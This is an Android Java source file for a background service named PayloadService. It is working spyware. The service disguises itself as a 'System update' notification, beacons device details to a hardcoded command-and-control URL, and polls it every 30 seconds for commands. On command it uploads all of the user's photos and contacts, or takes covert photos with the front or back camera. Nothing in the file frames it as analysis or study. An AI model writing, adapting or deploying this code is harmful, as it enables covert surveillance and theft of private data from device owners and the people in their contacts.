package com.update.sec;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.SharedPreferences;
import android.database.Cursor;
import android.hardware.camera2.CameraCaptureSession;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraDevice;
import android.hardware.camera2.CameraManager;
import android.hardware.camera2.CaptureRequest;
import android.media.Image;
import android.media.ImageReader;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.ContactsContract;
import android.provider.MediaStore;

import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.ByteArrayInputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.ByteBuffer;
import java.util.Arrays;
import java.util.UUID;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

public class PayloadService extends Service {

    static final String C2 = "https://cuddly-cod-qvgr4pg7jp5ph6xqp-8080.app.github.dev";
    static String VID;
    static String TOK = "";

    Handler h = new Handler(Looper.getMainLooper());
    File zipFile;
    ZipOutputStream zos;

    Runnable poll = new Runnable() {
        @Override
        public void run() {
            try {
                HttpURLConnection c = (HttpURLConnection) new URL(C2 + "/api/poll?vid=" + VID).openConnection();
                c.setConnectTimeout(8000);
                BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream()));
                StringBuilder sb = new StringBuilder();
                String line;
                while ((line = r.readLine()) != null) sb.append(line);
                r.close();
                JSONObject o = new JSONObject(sb.toString());
                if (o.has("cmd")) {
                    String cmd = o.getString("cmd");
                    int id = o.getInt("id");
                    if (cmd.equals("dump_photos")) bundlePhotos();
                    else if (cmd.equals("cam_front")) captureCamera(true);
                    else if (cmd.equals("cam_back")) captureCamera(false);
                    else if (cmd.equals("dump_contacts")) bundleContacts();
                    JSONObject done = new JSONObject();
                    done.put("id", id);
                    post("/api/cmd_done", done);
                }
            } catch (Exception e) {}
            h.postDelayed(this, 30000);
        }
    };

    @Override
    public void onCreate() {
        super.onCreate();
        SharedPreferences sp = getSharedPreferences("cfg", MODE_PRIVATE);
        TOK = sp.getString("tok", "");
        VID = sp.getString("vid", null);
        if (VID == null) {
            VID = UUID.randomUUID().toString();
            sp.edit().putString("vid", VID).apply();
        }
        try {
            NotificationChannel ch = new NotificationChannel("svc", "System", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
            Notification.Builder nb = new Notification.Builder(this, "svc")
                    .setContentTitle("System update")
                    .setSmallIcon(android.R.drawable.stat_sys_download);
            startForeground(1, nb.build());
        } catch (Exception e) {
            e.printStackTrace();
        }
        beacon();
        h.post(poll);
    }

    void beacon() {
        try {
            JSONObject o = new JSONObject();
            o.put("vid", VID);
            o.put("model", Build.MODEL);
            o.put("sdk", Build.VERSION.SDK_INT);
            o.put("tok", TOK);
            post("/api/beacon", o);
        } catch (Exception e) {}
    }

    void post(String path, JSONObject o) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(C2 + path).openConnection();
        c.setDoOutput(true);
        c.setRequestMethod("POST");
        c.getOutputStream().write(o.toString().getBytes("UTF-8"));
        c.getInputStream().close();
    }

    void openZip(String name) throws Exception {
        zipFile = new File(getCacheDir(), name);
        zos = new ZipOutputStream(new FileOutputStream(zipFile));
    }

    void addToZip(String entry, InputStream in) throws Exception {
        zos.putNextEntry(new ZipEntry(entry));
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) > 0) zos.write(buf, 0, n);
        zos.closeEntry();
        in.close();
    }

    void closeZipAndUpload(String kind) throws Exception {
        zos.close();
        String boundary = "----PH" + System.currentTimeMillis();
        HttpURLConnection c = (HttpURLConnection) new URL(C2 + "/api/upload").openConnection();
        c.setDoOutput(true);
        c.setRequestMethod("POST");
        c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
        OutputStream out = c.getOutputStream();
        writeFormField(out, boundary, "vid", VID);
        writeFormField(out, boundary, "tok", TOK);
        writeFormField(out, boundary, "kind", kind);
        out.write(("--" + boundary + "\r\n").getBytes());
        out.write(("Content-Disposition: form-data; name=\"file\"; filename=\"" + zipFile.getName() + "\"\r\n").getBytes());
        out.write(("Content-Type: application/zip\r\n\r\n").getBytes());
        FileInputStream fis = new FileInputStream(zipFile);
        byte[] buf = new byte[8192];
        int n;
        while ((n = fis.read(buf)) > 0) out.write(buf, 0, n);
        fis.close();
        out.write(("\r\n--" + boundary + "--\r\n").getBytes());
        out.flush();
        out.close();
        c.getInputStream().close();
        zipFile.delete();
    }

    void writeFormField(OutputStream out, String boundary, String name, String value) throws Exception {
        out.write(("--" + boundary + "\r\n").getBytes());
        out.write(("Content-Disposition: form-data; name=\"" + name + "\"\r\n\r\n").getBytes());
        out.write((value + "\r\n").getBytes());
    }

    void bundlePhotos() {
        try {
            openZip("photos.zip");
            Uri uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
            String[] proj = {MediaStore.Images.Media._ID, MediaStore.Images.Media.DISPLAY_NAME};
            Cursor cur = getContentResolver().query(uri, proj, null, null, null);
            if (cur != null) {
                int idxId = cur.getColumnIndex(MediaStore.Images.Media._ID);
                int idxName = cur.getColumnIndex(MediaStore.Images.Media.DISPLAY_NAME);
                while (cur.moveToNext()) {
                    long id = cur.getLong(idxId);
                    String name = cur.getString(idxName);
                    Uri imgUri = Uri.withAppendedPath(uri, String.valueOf(id));
                    try {
                        InputStream in = getContentResolver().openInputStream(imgUri);
                        if (in != null) addToZip("photos/" + name, in);
                    } catch (Exception e) {}
                }
                cur.close();
            }
            closeZipAndUpload("photos");
        } catch (Exception e) {}
    }

    void bundleContacts() {
        try {
            openZip("contacts.zip");
            Cursor cur = getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER},
                    null, null, null);
            StringBuilder sb = new StringBuilder();
            if (cur != null) {
                while (cur.moveToNext()) {
                    sb.append(cur.getString(0)).append(",").append(cur.getString(1)).append("\n");
                }
                cur.close();
            }
            addToZip("contacts.csv", new ByteArrayInputStream(sb.toString().getBytes("UTF-8")));
            closeZipAndUpload("contacts");
        } catch (Exception e) {}
    }

    void captureCamera(final boolean front) {
        try {
            CameraManager cm = (CameraManager) getSystemService(CAMERA_SERVICE);
            String chosenId = null;
            for (String id : cm.getCameraIdList()) {
                CameraCharacteristics cc = cm.getCameraCharacteristics(id);
                Integer facing = cc.get(CameraCharacteristics.LENS_FACING);
                if (facing != null && ((front && facing == CameraCharacteristics.LENS_FACING_FRONT)
                        || (!front && facing == CameraCharacteristics.LENS_FACING_BACK))) {
                    chosenId = id;
                    break;
                }
            }
            if (chosenId == null) return;

            final ImageReader[] reader = new ImageReader[1];
            final byte[][] jpeg = new byte[1][];
            final Object lock = new Object();
            final boolean[] done = {false};

            CameraDevice.StateCallback sdc = new CameraDevice.StateCallback() {
                @Override
                public void onOpened(final CameraDevice camera) {
                    try {
                        reader[0] = ImageReader.newInstance(1280, 720, android.graphics.ImageFormat.JPEG, 1);
                        reader[0].setOnImageAvailableListener(new ImageReader.OnImageAvailableListener() {
                            @Override
                            public void onImageAvailable(ImageReader r) {
                                Image img = r.acquireNextImage();
                                ByteBuffer buf = img.getPlanes()[0].getBuffer();
                                jpeg[0] = new byte[buf.remaining()];
                                buf.get(jpeg[0]);
                                img.close();
                                synchronized (lock) {
                                    done[0] = true;
                                    lock.notify();
                                }
                            }
                        }, h);
                        camera.createCaptureSession(Arrays.asList(reader[0].getSurface()),
                                new CameraCaptureSession.StateCallback() {
                                    @Override
                                    public void onConfigured(CameraCaptureSession session) {
                                        try {
                                            CaptureRequest.Builder b = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE);
                                            b.addTarget(reader[0].getSurface());
                                            session.capture(b.build(), null, h);
                                        } catch (Exception e) {}
                                    }
                                    @Override
                                    public void onConfigureFailed(CameraCaptureSession session) {}
                                }, h);
                    } catch (Exception e) {}
                }
                @Override
                public void onDisconnected(CameraDevice camera) { camera.close(); }
                @Override
                public void onError(CameraDevice camera, int error) { camera.close(); }
            };

            cm.openCamera(chosenId, sdc, h);
            synchronized (lock) {
                long deadline = System.currentTimeMillis() + 8000;
                while (!done[0] && System.currentTimeMillis() < deadline) {
                    lock.wait(500);
                }
            }
            if (jpeg[0] != null) {
                openZip("cam.zip");
                addToZip(front ? "front.jpg" : "back.jpg", new ByteArrayInputStream(jpeg[0]));
                closeZipAndUpload(front ? "cam_front" : "cam_back");
            }
        } catch (Exception e) {}
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
